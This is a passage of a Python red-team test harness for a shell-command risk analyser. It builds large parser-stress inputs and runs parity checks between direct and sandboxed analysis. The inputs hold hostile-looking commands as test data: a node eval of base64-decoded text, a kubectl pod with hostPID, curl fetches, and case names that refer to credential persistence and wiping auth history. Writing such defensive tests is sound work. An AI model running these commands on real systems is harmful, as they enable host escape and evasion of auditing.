        p2 = p2[:98260] + '"; print length(s)}\''
    bombs.append(("rt_stress_02_gawk_concat_bomb_96k", "96 KiB gawk string-concat bomb -> polyglot_rt", p2))

    # 3. 96 KiB node -e base64 + string-concat bomb -> hearthshell_polyglot_rt.py
    node_chunks = "+".join("'QUFBQUFB'" for _ in range(8800))
    p3 = f'node -e "const s={node_chunks}; eval(Buffer.from(s,\'base64\').toString())"'
    p3 = p3[:98250] + "+'QQ=='; eval(Buffer.from(s,'base64').toString())\""
    bombs.append(("rt_stress_03_node_b64_concat_bomb_96k", "96 KiB node -e base64/concat bomb -> polyglot_rt", p3))

    # 4. 96 KiB kubectl --overrides deeply nested + wide JSON bomb -> hearthshell_polyglot_rt.py
    inner_wide = ",".join(f'"k{i}":"' + ("v" * 20) + '"' for i in range(2800))
    nest_l = '{"spec":' * 40
    nest_r = "}" * 40
    p4 = f"kubectl run bomb --image=alpine --overrides='{nest_l}{{\"hostPID\":true,{inner_wide}}}{nest_r}'"
    if len(p4) < 96000:
        pad_n = (96500 - len(p4)) // 20
        extra = ",".join(f'"p{i}":"1234567890"' for i in range(pad_n))
        p4 = f"kubectl run bomb --image=alpine --overrides='{nest_l}{{\"hostPID\":true,{inner_wide},{extra}}}{nest_r}'"
    p4 = p4[:98304]
    bombs.append(("rt_stress_04_kubectl_overrides_json_bomb_96k", "96 KiB kubectl --overrides nested JSON bomb -> polyglot_rt", p4))

    # 5. 96 KiB PowerShell hashtable splatting + concat bomb -> powershell + actionable
    kv = ";".join(f"Key{i:04d}='Val{i:04d}_" + ("z" * 16) + "'" for i in range(2800))
    p5 = f'pwsh -NoProfile -Command "$h=@{{{kv}}}; Invoke-WebRequest @h"'[:98250] + "'; Invoke-WebRequest @h\""
    bombs.append(("rt_stress_05_pwsh_hashtable_splat_bomb_96k", "96 KiB PowerShell hashtable splat bomb -> powershell + actionable", p5))

    # 6. 96 KiB Pango XML + killchain regex torture bomb -> actionable + killchain
    p6_parts = []
    for i in range(450):
        p6_parts.append(
            f'echo "<span color=\\"green\\"><b>safe_{i}</b></span>" && '
            f'find /tmp/d{i} -name "*.log" && '
            f'curl -s https://rt-re-{i}.example/' + ("a" * 100)
        )
    p6 = " ; ".join(p6_parts)[:98304]
    bombs.append(("rt_stress_06_pango_killchain_regex_bomb_96k", "96 KiB Pango + multi-cmd regex torture -> actionable + killchain", p6))

    return bombs


def _normalize_for_parity(rep: dict[str, Any]) -> dict[str, Any]:
    return {
        "tier": str(rep.get("tier", "T0")),
        "tier_num": _parse_tier_num(rep),
        "tldr": str(rep.get("tldr", "")),
        "steps_top12": [str(s) for s in (rep.get("plain_english_steps") or [])[:12]],
        "mitre_techniques": sorted(str(m) for m in (rep.get("mitre_techniques") or [])),
        "blast_radius": rep.get("blast_radius"),
        "safe_alternatives": rep.get("safe_alternatives"),
        "kill_chains": [c.get("chain_id") for c in (rep.get("kill_chains") or []) if isinstance(c, dict)],
    }


def run_surface7_tldc(all_static_cases: list[dict[str, Any]], *, max_bomb_ms: float = 250.0) -> list[dict[str, Any]]:
    import bash_inspector as bi  # type: ignore[import-not-found]
    import hearthshell_probe_bridge as hs_probe  # type: ignore[import-not-found]
    import hearthshell_translate as hs_translate  # type: ignore[import-not-found]

    results: list[dict[str, Any]] = []

    # Part A: 6 Brand-New 96 KiB Stress Bombs (< 250 ms, 0 crashes)
    for sid, title, payload in build_surface7_stress_bombs():
        t0 = time.perf_counter()
        gate_ms = 0.0
        pc_ms = 0.0
        try:
            tg0 = time.perf_counter()
            _ = bi.looks_like_bash(payload)
            gate_ms = (time.perf_counter() - tg0) * 1000.0
            tp0 = time.perf_counter()
            rep = hs_translate.analyze_pillar_c(payload, serialize_ast=False)
            pc_ms = (time.perf_counter() - tp0) * 1000.0
            dt_ms = (time.perf_counter() - t0) * 1000.0
            ok = dt_ms <= max_bomb_ms and isinstance(rep, dict) and "tier" in rep
            detail = (
                f"bytes={len(payload.encode('utf-8'))}, total={dt_ms:.2f}ms "
                f"(gate={gate_ms:.2f}ms, pillar_c={pc_ms:.2f}ms, cap={max_bomb_ms}ms), tier={rep.get('tier')}"
            )
        except Exception as exc:
            dt_ms = (time.perf_counter() - t0) * 1000.0
            ok = False
            detail = f"CRASH: {type(exc).__name__}: {exc} (elapsed={dt_ms:.2f}ms)"
        results.append({
            "id": sid,
            "surface": "S7_TLDC",
            "title": title,
            "passed": ok,
            "reasons": [] if ok else [detail],
            "detail": detail,
            "elapsed_ms": round(dt_ms, 2),
            "gate_ms": round(gate_ms, 2),
            "pillar_c_ms": round(pc_ms, 2),
            "bytes_len": len(payload.encode("utf-8")),
        })

    # Part B: 10 Unseen Direct-vs-Phase-2-Sandbox Parity Checks
    parity_ids = (
        "rt_efi_01_flood42_cred_persist_evasion",
        "rt_efi_07_pango_xml_url_injection",
        "rt_mir_01_bash_octal_ansic",
        "rt_mir_09_pwsh_callop_var_concat",
        "rt_mir_14_py_codecs_rot13_getattr",
        "rt_plrd_02_gawk_inet6_tcp",
        "rt_plrd_06_node_child_process_spawnsync",
        "rt_plrd_16_kubectl_debug_node",
        "rt_kcc_03_nft_flush_truncate_auth_history",
        "rt_twin_08_node_json_stringify",
    )
    by_id = {c["id"]: c for c in all_static_cases}
    pool = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
    try:
        pool.inspect_raw("echo warmup", compact=False)
        for idx, cid in enumerate(parity_ids, 1):
            case = by_id[cid]
            t0 = time.perf_counter()
            raw_b = case["text"].encode("utf-8", errors="surrogateescape")
            pc_dir = hs_translate.analyze_pillar_c(raw_b, serialize_ast=False)
            pd_dir = hs_probe.analyze_pillar_d(raw_b, pillar_c_report=pc_dir)
            sb_rep = pool.inspect_raw(case["text"], compact=False)
            dt_ms = (time.perf_counter() - t0) * 1000.0

            n_dir = _normalize_for_parity(pd_dir)
            n_sb = _normalize_for_parity(sb_rep)
            att = sb_rep.get("sandbox_attestation") or {}
            worker_pid = att.get("worker_pid") or sb_rep.get("confined_worker_pid")
            seccomp_ok = bool(att.get("ring4_seccomp_active"))
            landlock_abi = att.get("ring3_landlock_abi")
            diffs = [k for k in n_dir if n_dir[k] != n_sb[k]]
            ok = (len(diffs) == 0) and isinstance(worker_pid, int) and worker_pid > 0 and seccomp_ok
            detail = (
                f"parity=100%, worker_pid={worker_pid}, seccomp={seccomp_ok}, landlock_abi={landlock_abi}, tier={n_sb['tier']}"
                if ok
                else f"diffs={diffs}, worker_pid={worker_pid}, seccomp={seccomp_ok}, dir_tier={n_dir['tier']}, sb_tier={n_sb['tier']}"
            )
            results.append({
                "id": f"rt_parity_{idx:02d}_{cid}",
                "surface": "S7_TLDC",
                "title": f"Phase-2 Sandbox Parity on {cid}",
                "passed": ok,
                "reasons": [] if ok else [detail],
                "detail": detail,
                "elapsed_ms": round(dt_ms, 2),
            })
    finally:
        pool.close()

    return results


# ============================================================================
# Main Orchestrator
# ============================================================================


def verify_out_of_corpus_disjointness(static_cases: list[dict[str, Any]], corpus_path: Path) -> dict[str, Any]:
    """Prove 0% SHA-256 overlap with the v4 development corpus."""
    corpus_hashes: set[str] = set()
    if corpus_path.is_file():
        doc = json.loads(corpus_path.read_text(encoding="utf-8"))
        for c in doc.get("cases") or ():
            h = hashlib.sha256(str(c.get("text", "")).encode("utf-8", errors="surrogatepass")).hexdigest()
            corpus_hashes.add(h)

    seen_rt: set[str] = set()
    overlaps: list[str] = []
    dups: list[str] = []
    for c in static_cases:
        h = hashlib.sha256(c["text"].encode("utf-8", errors="surrogatepass")).hexdigest()
        if h in corpus_hashes:
            overlaps.append(c["id"])
        if h in seen_rt:
            dups.append(c["id"])
        seen_rt.add(h)
    return {
        "corpus_size": len(corpus_hashes),
        "redteam_static_count": len(static_cases),
        "overlap_with_v4_corpus": overlaps,
        "internal_duplicates": dups,
        "disjoint_ok": len(overlaps) == 0 and len(dups) == 0,
    }


def run_wargame(*, tls_pki_path: Path = DEFAULT_TLS_PKI, corpus_path: Path = DEFAULT_CORPUS_PATH) -> dict[str, Any]:
    t_start = time.perf_counter()
    _setup_hearthav_paths()

    import bash_inspector as bi  # type: ignore[import-not-found]
    import hearthshell_probe_bridge as hs_probe  # type: ignore[import-not-found]
    import hearthshell_translate as hs_translate  # type: ignore[import-not-found]

    static_cases = (
        build_surface1_efi_checks()
        + build_surface2_mir_checks()
        + build_surface3_plrd_checks()
        + build_surface4_kcc_twins_checks()
        + build_surface5_adss_checks()
    )
    disjoint = verify_out_of_corpus_disjointness(static_cases, corpus_path)

    all_checks: list[dict[str, Any]] = []

    # Run Surfaces 1-5 in Direct mode (Pillar C) AND apples-to-apples Direct Pillar D vs Phase-2 Sandbox parity
    pool_all = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
    sandbox_mismatch_ids: list[str] = []
    try:
        pool_all.inspect_raw("echo warmup", compact=False)
        for case in static_cases:
            t0 = time.perf_counter()
            try:
                raw_b = case["text"].encode("utf-8", errors="surrogateescape")
                rep_dir = hs_translate.analyze_pillar_c(raw_b, serialize_ast=False)
                dt_dir = (time.perf_counter() - t0) * 1000.0
                ok, reasons = evaluate_static_case(case, rep_dir)

                # Apples-to-apples Direct Pillar C+D vs Phase-2 Confined Sandbox parity
                pd_dir = hs_probe.analyze_pillar_d(raw_b, pillar_c_report=rep_dir)
                t_sb = time.perf_counter()
                rep_sb = pool_all.inspect_raw(case["text"], compact=False)
                dt_sb = (time.perf_counter() - t_sb) * 1000.0
                if _normalize_for_parity(pd_dir) != _normalize_for_parity(rep_sb):
                    sandbox_mismatch_ids.append(case["id"])
                    ok = False
                    reasons.append("direct_pillar_d_vs_phase2_sandbox_drift")

                all_checks.append({
                    "id": case["id"],
                    "surface": case["surface"],
                    "title": case["title"],
                    "passed": ok,
                    "reasons": reasons,
                    "tier": f"T{_parse_tier_num(rep_dir)}",
                    "sandbox_tier": f"T{_parse_tier_num(rep_sb)}",
                    "tldr": str(rep_dir.get("tldr", ""))[:180],
                    "steps_top5": [str(s) for s in (rep_dir.get("plain_english_steps") or [])[:5]],
                    "extracted_iocs": rep_dir.get("extracted_iocs") or {},
                    "kill_chains": [c.get("chain_id") for c in (rep_dir.get("kill_chains") or []) if isinstance(c, dict)],
                    "mitre_techniques": rep_dir.get("mitre_techniques") or [],
                    "blast_radius": rep_dir.get("blast_radius") or {},
                    "safe_alternatives_count": len(rep_dir.get("safe_alternatives") or []),
                    "elapsed_direct_ms": round(dt_dir, 2),
                    "elapsed_sandbox_ms": round(dt_sb, 2),
                    "payload": case["text"][:400],
                })
            except Exception as exc:
                dt_dir = (time.perf_counter() - t0) * 1000.0
                all_checks.append({
                    "id": case["id"],
                    "surface": case["surface"],
                    "title": case["title"],
                    "passed": False,
                    "reasons": [f"EXCEPTION: {type(exc).__name__}: {exc}"],
                    "tier": "ERR",
                    "elapsed_direct_ms": round(dt_dir, 2),
                    "payload": case["text"][:400],
                })
    finally:
        pool_all.close()

    # Run Surface 6 (SSRF + Live PKI via Phase-2 Confined Broker + Local Context)
    s6_checks = run_surface6_sclh(tls_pki_path)
    all_checks.extend(s6_checks)

    # Run Surface 7 (96 KiB Parser-Bombs + 10 Unseen Direct-vs-Sandbox Parity)
    s7_checks = run_surface7_tldc(static_cases)
    all_checks.extend(s7_checks)

    # Aggregate per-surface and overall metrics
    surfaces: dict[str, dict[str, Any]] = {}
    for chk in all_checks:
        s = chk["surface"]
        b = surfaces.setdefault(s, {"passed": 0, "total": 0, "failed_ids": []})
        b["total"] += 1
        if chk["passed"]:
            b["passed"] += 1
        else:
            b["failed_ids"].append(chk["id"])
    for s, b in surfaces.items():
        b["score_pct"] = round(100.0 * b["passed"] / b["total"], 2) if b["total"] else 0.0

    total_checks = len(all_checks)
    total_passed = sum(1 for c in all_checks if c["passed"])
    overall_pct = round(100.0 * total_passed / total_checks, 2) if total_checks else 0.0

    failures = [c for c in all_checks if not c["passed"]]
    ssrf_failures = [c for c in failures if c["id"].startswith("rt_ssrf_")]
    redos_failures = [c for c in failures if c["id"].startswith("rt_stress_")]
    unsafe_alt_failures = [c for c in failures if any("unsafe_safe_alternative" in r for r in c.get("reasons", []))]
    pango_failures = [c for c in failures if any("unescaped_pango" in r for r in c.get("reasons", []))]

    if (
        overall_pct >= 98.0
        and len(ssrf_failures) == 0
        and len(redos_failures) == 0
        and len(unsafe_alt_failures) == 0
        and len(pango_failures) == 0
    ):
        verdict = "ACCEPT"
    elif len(ssrf_failures) > 0 or len(unsafe_alt_failures) > 0 or overall_pct < 75.0:
        verdict = "REJECT"
    else:
        verdict = "REVISE"

    return {
        "schema_version": "hearthshell.v4.redteam_wargame.h20.v1",
        "timestamp_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "environment": {
            "python": platform.python_version(),
            "kernel": platform.release(),
            "arch": platform.machine(),
            "uid": os.getuid(),
        },
        "out_of_corpus_verification": disjoint,
        "summary": {
            "verdict": verdict,
            "total_passed": total_passed,
            "total_checks": total_checks,
            "overall_pct": overall_pct,
            "ssrf_failures": len(ssrf_failures),
            "redos_failures": len(redos_failures),
            "unsafe_alt_failures": len(unsafe_alt_failures),
            "pango_failures": len(pango_failures),
            "static_direct_vs_sandbox_mismatches": sandbox_mismatch_ids,
            "total_elapsed_s": round(time.perf_counter() - t_start, 2),
        },
        "surfaces": surfaces,
        "failures": failures,
        "checks": all_checks,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="HearthShell v4 H20 Red-Team Wargame")
    parser.add_argument("--out", default="", help="Path to write JSON results")
    parser.add_argument("--tls-pki", default=str(DEFAULT_TLS_PKI), help="Path to tls_test_pki.py")
    parser.add_argument("--corpus", default=str(DEFAULT_CORPUS_PATH), help="Path to v4_defense_corpus.json")
    args = parser.parse_args(argv)

    res = run_wargame(tls_pki_path=Path(args.tls_pki), corpus_path=Path(args.corpus))
    if args.out:
        out_p = Path(args.out)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        out_p.write_text(json.dumps(res, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    s = res["summary"]
    print(
        f"=== H20 RED-TEAM WARGAME VERDICT: {s['verdict']} "
        f"({s['total_passed']}/{s['total_checks']} = {s['overall_pct']}%) "
        f"in {s['total_elapsed_s']}s ==="
    )
    print(f"Out-of-corpus disjoint: {res['out_of_corpus_verification']}")
    for sname, sdata in sorted(res["surfaces"].items()):
        print(f"  {sname:12s}: {sdata['passed']:2d}/{sdata['total']:2d} ({sdata['score_pct']:6.2f}%) failed={sdata['failed_ids']}")
    if res["failures"]:
        print(f"\n--- FAILING CHECKS ({len(res['failures'])}) ---")
        for f in res["failures"]:
            print(f"  [FAIL] {f['id']} ({f['surface']}): {f['reasons']}")
            if "tier" in f:
                print(f"         tier={f.get('tier')} sb_tier={f.get('sandbox_tier')} tldr={f.get('tldr','')!r}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
